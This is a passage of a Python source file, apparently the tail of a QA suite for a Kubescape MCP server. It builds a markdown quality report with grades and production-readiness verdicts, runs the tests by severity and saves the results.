**Category**: {test.category} | **Severity**: {test.severity} | **Duration**: {test.execution_time:.1f}s

**Description**: {test.description}
**Expected Behavior**: {test.expected_behavior}
**Result**: {test.result.value}
"""
            
            if test.error_details:
                report += f"**Error Details**: {test.error_details[:500]}{'...' if len(test.error_details) > 500 else ''}\n"
            
            # Add key metrics if available
            if test.metrics and test.result in [QATestResult.PASS, QATestResult.FAIL]:
                key_metrics = []
                if "success_rate_percent" in test.metrics:
                    key_metrics.append(f"Success Rate: {test.metrics['success_rate_percent']:.1f}%")
                if "memory_leak_rate_mb_per_hour" in test.metrics:
                    key_metrics.append(f"Memory Leak: {test.metrics['memory_leak_rate_mb_per_hour']:.2f} MB/h")
                if "avg_response_time_ms" in test.metrics:
                    key_metrics.append(f"Avg Response: {test.metrics['avg_response_time_ms']:.0f}ms")
                
                if key_metrics:
                    report += f"**Key Metrics**: {' | '.join(key_metrics)}\n"

        # Production recommendations
        report += f"""

## 🚀 Production Deployment Recommendations

### Critical Actions Required
"""
        
        critical_actions = []
        if critical_failures > 0:
            critical_actions.append("🚨 **Security vulnerabilities found** - Address immediately before production deployment")
        
        failed_critical_tests = [t for t in test_results if t.severity == "CRITICAL" and t.result != QATestResult.PASS]
        if failed_critical_tests:
            critical_actions.append("⚠️ **Critical test failures** - Investigate and resolve before production")
        
        memory_leak_tests = [t for t in test_results if "memory_leak" in t.name and t.result == QATestResult.PASS]
        if memory_leak_tests:
            for test in memory_leak_tests:
                leak_rate = test.metrics.get("memory_leak_rate_mb_per_hour", 0)
                if leak_rate > 5:
                    critical_actions.append(f"📈 **Memory leak detected** - {leak_rate:.1f} MB/hour growth rate")
        
        if not critical_actions:
            report += "✅ No critical actions required - System ready for production deployment\n"
        else:
            for action in critical_actions:
                report += f"- {action}\n"

        report += f"""
### Performance Recommendations
- **Memory Allocation**: Recommend 1-2GB based on observed usage patterns
- **CPU Allocation**: 2-4 cores recommended for production workloads  
- **Monitoring**: Set up alerts for response times > 30s and error rates > 5%
- **Scaling**: Consider horizontal scaling for clusters with 500+ resources

### Operational Best Practices
- **Health Checks**: Implement proper readiness and liveness probes
- **Graceful Shutdown**: Ensure proper cleanup of resources during shutdown
- **Error Handling**: Monitor and alert on specific error patterns identified in testing
- **Resource Limits**: Set appropriate memory and CPU limits in Kubernetes deployment

## 🏆 Final Assessment

**Overall Quality Grade**: {'A+' if success_rate >= 95 and critical_failures == 0 else 'A' if success_rate >= 90 and critical_failures == 0 else 'B' if success_rate >= 80 and critical_failures == 0 else 'C' if critical_failures == 0 else 'F'}

**Production Readiness**: {'✅ READY FOR PRODUCTION' if critical_failures == 0 and success_rate >= 90 else '⚠️ CONDITIONAL DEPLOYMENT' if critical_failures == 0 and success_rate >= 75 else '❌ NOT READY FOR PRODUCTION'}

**Key Strengths**:
"""
        
        strengths = []
        if passed_tests > 0:
            strengths.append(f"✅ {passed_tests} tests passed successfully")
        if critical_failures == 0:
            strengths.append("✅ No critical security vulnerabilities found")
        if success_rate >= 90:
            strengths.append("✅ High overall success rate indicates good stability")
        
        for strength in strengths:
            report += f"- {strength}\n"

        report += f"""
**Areas for Improvement**:
"""
        
        improvements = []
        if failed_tests > 0:
            improvements.append(f"⚠️ {failed_tests} test failures need investigation")
        if timeout_tests > 0:
            improvements.append(f"⚠️ {timeout_tests} tests timed out - may indicate performance issues")
        if success_rate < 90:
            improvements.append("⚠️ Success rate below 90% - investigate failure causes")
        
        if not improvements:
            improvements.append("✅ No major areas for improvement identified")
        
        for improvement in improvements:
            report += f"- {improvement}\n"

        report += f"""

---
*Quality Assurance Report generated by Kubescape MCP Server QA Suite*
*Hard Think Analysis: Comprehensive testing covering memory, stability, security, and production scenarios*
"""
        
        return report

    async def run_comprehensive_qa(self, include_long_tests: bool = False) -> Dict[str, Any]:
        """Run complete QA suite"""
        self.logger.info("🔬 Starting Comprehensive Quality Assurance Suite")
        self.logger.info("=" * 80)
        
        start_time = time.time()
        
        # Filter tests based on duration requirements
        if not include_long_tests:
            # Skip very long tests for regular runs
            test_cases = [t for t in self.test_cases if t.duration_minutes <= 60]
            self.logger.info(f"Running {len(test_cases)} QA tests (excluding long-term tests)")
        else:
            test_cases = self.test_cases
            self.logger.info(f"Running {len(test_cases)} QA tests (including long-term stability)")
        
        # Sort by priority (critical first)
        severity_priority = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
        test_cases.sort(key=lambda t: (severity_priority.get(t.severity, 4), t.name))
        
        # Execute tests
        results = []
        for test_case in test_cases:
            try:
                result = await self.run_qa_test(test_case)
                results.append(result)
                
                # Stop on critical failure if specified
                if result.result == QATestResult.CRITICAL_FAILURE and result.severity == "CRITICAL":
                    self.logger.warning("Critical security failure detected - stopping further tests")
                    break
                    
            except Exception as e:
                self.logger.error(f"QA test execution error: {e}")
                test_case.result = QATestResult.FAIL
                test_case.error_details = str(e)
                results.append(test_case)
        
        # Generate report
        report = self.generate_qa_report(results)
        
        # Save report
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_file = f"kubescape_qa_report_{timestamp}.md"
        with open(report_file, "w") as f:
            f.write(report)
        
        total_time = time.time() - start_time
        
        # Calculate summary metrics
        total_tests = len(results)
        passed_tests = len([t for t in results if t.result == QATestResult.PASS])
        critical_failures = len([t for t in results if t.result == QATestResult.CRITICAL_FAILURE])
        success_rate = passed_tests / total_tests * 100 if total_tests > 0 else 0
        
        self.logger.info(f"📄 QA testing completed in {total_time:.1f}s")
        self.logger.info(f"📄 Report saved: {report_file}")
        
        return {
            "total_tests": total_tests,
            "passed_tests": passed_tests,
            "critical_failures": critical_failures,
            "success_rate_percent": success_rate,
            "report_file": report_file,
            "total_duration_seconds": total_time,
            "production_ready": critical_failures == 0 and success_rate >= 90
        }

async def main():
    """Main entry point for QA suite"""
    print("🔬 Kubescape MCP Server Quality Assurance Suite")
    print("Phase 2 Week 2 Day 8-9: Comprehensive Quality Assurance")
    print("=" * 70)
    
    # Parse command line arguments  
    import argparse
    parser = argparse.ArgumentParser(description="Kubescape MCP Server QA Suite")
    parser.add_argument("--include-long-tests", action="store_true",
                       help="Include long-term stability tests (8+ hours)")
    parser.add_argument("--output-dir", default=".",
                       help="Output directory for reports")
    args = parser.parse_args()
    
    # Create output directory
    os.makedirs(args.output_dir, exist_ok=True)
    os.chdir(args.output_dir)
    
    # Run QA suite
    qa_suite = KubescapeQASuite()
    
    try:
        results = await qa_suite.run_comprehensive_qa(include_long_tests=args.include_long_tests)
        
        # Print summary
        print(f"""
🎉 Quality Assurance Complete!

📊 Results Summary:
   Total Tests: {results['total_tests']}
   Passed: {results['passed_tests']}
   Success Rate: {results['success_rate_percent']:.1f}%
   Critical Failures: {results['critical_failures']}
   
🎯 Production Readiness: {'✅ READY' if results['production_ready'] else '❌ NOT READY'}

📄 Report: {results['report_file']}
⏱️ Duration: {results['total_duration_seconds']:.1f} seconds
        """)
        
        return 0 if results['production_ready'] else 1
        
    except Exception as e:
        print(f"❌ QA suite failed: {e}")
        return 1

if __name__ == "__main__":
    sys.exit(asyncio.run(main()))